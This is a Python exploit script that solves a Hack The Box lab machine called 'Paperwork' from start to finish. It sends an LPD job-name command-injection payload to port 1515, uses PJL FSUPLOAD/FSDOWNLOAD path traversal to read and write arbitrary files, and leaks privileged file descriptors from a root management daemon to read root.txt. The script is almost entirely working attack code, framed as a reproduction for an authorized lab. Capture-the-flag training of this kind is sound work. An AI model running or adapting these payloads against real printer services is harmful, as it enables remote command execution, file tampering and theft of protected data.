#!/usr/bin/env python3
"""Paperwork, end to end reproduction.

Scope: authorized HTB lab instance only. Target, callback address and the
administrator password are supplied at run time. No credential or flag is
embedded.

Phases
  lpd   LPD job-name command injection (port 1515) to run a command as lp
  pjl   JetDirect/PJL file read and write on 127.0.0.1:9100 (run from the box)
  mgmt  trip a PJL security violation and collect the fd the root daemon sends

Typical order: `lpd` for a shell, then `pjl write` the archivist key, then
`mgmt` once you are archivist. Phases pjl and mgmt are loopback only, so they
run on the target through your shell, not from the attack host.

Requirements: python3 only.
"""

import argparse
import array
import socket
import sys
import time

VALID_QUEUES = ["archive_intake"]


def lpd_inject(host: str, port: int, queue: str, command: str, timeout: float = 10.0) -> str:
    """RFC 1179 receive-job with a quote breakout in the J line."""
    control = "\n".join([
        "Hpaperwork",
        "Parchivist",
        f"Jx'; {command}; '#",
        "Ctemporary",
    ]) + "\n"
    body = control.encode()

    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.sendall(b"\x02" + queue.encode() + b"\n")
        if sock.recv(1) != b"\x00":
            raise RuntimeError("queue rejected")

        # the header must arrive alone: the server reads it with one recv(1024)
        # and then reads exactly `size` bytes, so a combined send eats the body
        sock.sendall(b"\x02" + f"{len(body)} cfA001paperwork\n".encode())
        time.sleep(0.4)
        try:
            sock.recv(1)
        except socket.timeout:
            pass
        sock.sendall(body)
        time.sleep(0.4)

        data = b"paperwork\n"
        sock.sendall(b"\x03" + f"{len(data)} dfA001paperwork\n".encode())
        time.sleep(0.2)
        sock.sendall(data)

        sock.settimeout(timeout)
        try:
            return sock.recv(256).decode(errors="replace")
        except socket.timeout:
            return "(no response, command likely executed)"


def pjl_send(cmd: bytes, body: bytes = b"", host: str = "127.0.0.1",
             port: int = 9100, wait: float = 3.0) -> bytes:
    s = socket.create_connection((host, port), timeout=wait)
    s.sendall(cmd)
    if body:
        s.sendall(body)
    s.settimeout(wait)
    out = b""
    while True:
        try:
            chunk = s.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        out += chunk
    s.close()
    return out


def pjl_read(path: str, prefix: str) -> bytes:
    return pjl_send(f'@PJL FSUPLOAD NAME="{prefix}{path}" OFFSET=0 SIZE=999999\n'.encode())


def pjl_write(path: str, content: bytes, prefix: str) -> bytes:
    # NAME before SIZE, or the server regex rejects the command
    return pjl_send(f'@PJL FSDOWNLOAD NAME="{prefix}{path}" SIZE={len(content)}\n'.encode(), content)


def mgmt_leak(io_trigger: str = "../../../root/root.txt", sock_path: str = "/run/paperwork/mgmt.sock"):
    """Trip a PJL violation, then read whatever descriptors the daemon hands over."""
    try:
        pjl_send(f'@PJL FSUPLOAD NAME="{io_trigger}" OFFSET=0 SIZE=999999\n'.encode(), wait=1.0)
    except Exception as exc:
        print("[!] trigger:", exc)

    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(5)
    s.connect(sock_path)
    fds = array.array("i")
    msg, ancdata, _, _ = s.recvmsg(4096, socket.CMSG_SPACE(fds.itemsize))
    print("message:", msg[:200])

    for level, typ, data in ancdata:
        if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
            fds.frombytes(data[: len(data) - (len(data) % fds.itemsize)])
            print("fds:", list(fds))
            for fd in fds:
                try:
                    blob = __import__("os").pread(fd, 400000, 0).decode(errors="replace")
                    print(f"--- fd {fd} ({len(blob)} bytes) ---")
                    print(blob)
                except Exception as exc:
                    print("[!] pread:", exc)
    s.close()


def main():
    ap = argparse.ArgumentParser(description="Paperwork reproduction (authorized lab only)")
    ap.add_argument("phase", choices=["lpd", "pjl", "mgmt"])
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=1515)
    ap.add_argument("--queue", default="archive_intake")
    ap.add_argument("--cmd", help="command to run as lp (lpd phase)")
    ap.add_argument("--action", choices=["read", "write"], default="read", help="pjl phase")
    ap.add_argument("--path", help="path for pjl read/write")
    ap.add_argument("--prefix", default="../../../", help="traversal depth, instance specific")
    args = ap.parse_args()

    if args.phase == "lpd":
        if not args.cmd:
            ap.error("lpd phase needs --cmd")
        print(lpd_inject(args.host, args.port, args.queue, args.cmd))
    elif args.phase == "pjl":
        if args.action == "read":
            sys.stdout.buffer.write(pjl_read(args.path, args.prefix))
        else:
            print(pjl_write(args.path, sys.stdin.buffer.read(), args.prefix).decode(errors="replace"))
    else:
        mgmt_leak()


if __name__ == "__main__":
    main()